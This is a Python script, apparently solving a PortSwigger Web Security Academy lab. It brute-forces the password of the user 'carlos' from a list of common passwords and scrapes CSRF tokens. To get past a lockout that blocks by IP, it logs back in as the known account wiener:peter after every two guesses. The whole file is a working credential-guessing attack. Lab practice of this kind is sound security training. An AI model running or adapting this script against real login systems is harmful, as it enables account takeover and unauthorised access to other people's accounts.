import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE_URL = "https://0a3600d20414513d8003c17400520038.web-security-academy.net"

passwords = [
    "123456", "password", "12345678", "qwerty", "123456789", "12345", "1234", "111111", 
    "1234567", "dragon", "123123", "baseball", "abc123", "football", "monkey", "letmein", 
    "shadow", "master", "666666", "qwertyuiop", "123321", "mustang", "1234567890", "michael", 
    "654321", "superman", "1qaz2wsx", "7777777", "121212", "000000", "qazwsx", "123qwe", 
    "killer", "trustno1", "jordan", "jennifer", "zxcvbnm", "asdfgh", "hunter", "buster", 
    "soccer", "harley", "batman", "andrew", "tigger", "sunshine", "iloveyou", "2000", 
    "charlie", "robert", "thomas", "hockey", "ranger", "daniel", "starwars", "klaster", 
    "112233", "george", "computer", "michelle", "jessica", "pepper", "1111", "zxcvbn", 
    "555555", "11111111", "131313", "freedom", "777777", "pass", "maggie", "159753", 
    "aaaaaa", "ginger", "princess", "joshua", "cheese", "amanda", "summer", "love", 
    "ashley", "nicole", "chelsea", "biteme", "matthew", "access", "yankees", "987654321", 
    "dallas", "austin", "thunder", "taylor", "matrix", "mobilemail", "mom", "monitor", 
    "monitoring", "montana", "moon", "moscow"
]

def get_csrf_token(session, path):
    r = session.get(f"{BASE_URL}{path}", verify=False)
    if 'name="csrf"' in r.text:
        start = r.text.find('name="csrf" value="') + len('name="csrf" value="')
        end = r.text.find('"', start)
        return r.text[start:end]
    return None

def login(session, username, password):
    csrf = get_csrf_token(session, "/login")
    data = {
        "csrf": csrf,
        "username": username,
        "password": password
    }
    r = session.post(f"{BASE_URL}/login", data=data, verify=False, allow_redirects=False)
    return r.status_code == 302

def main():
    session = requests.Session()
    
    if not login(session, "wiener", "peter"):
        print("[-] Failed to login as wiener.")
        sys.exit(1)
    
    print("[+] Logged in as wiener. Starting brute-force...")
    
    for i in range(0, len(passwords), 2):
        if i + 1 < len(passwords):
            p1 = passwords[i]
            if login(session, "carlos", p1):
                print(f"[+] Success! Carlos password is: {p1}")
                sys.exit(0)
            
            p2 = passwords[i+1]
            if login(session, "carlos", p2):
                print(f"[+] Success! Carlos password is: {p2}")
                sys.exit(0)
        
        login(session, "wiener", "peter")
        
        if (i // 2) % 10 == 0:
            print(f"[*] Trying batch starting at {i}...")

if __name__ == "__main__":
    main()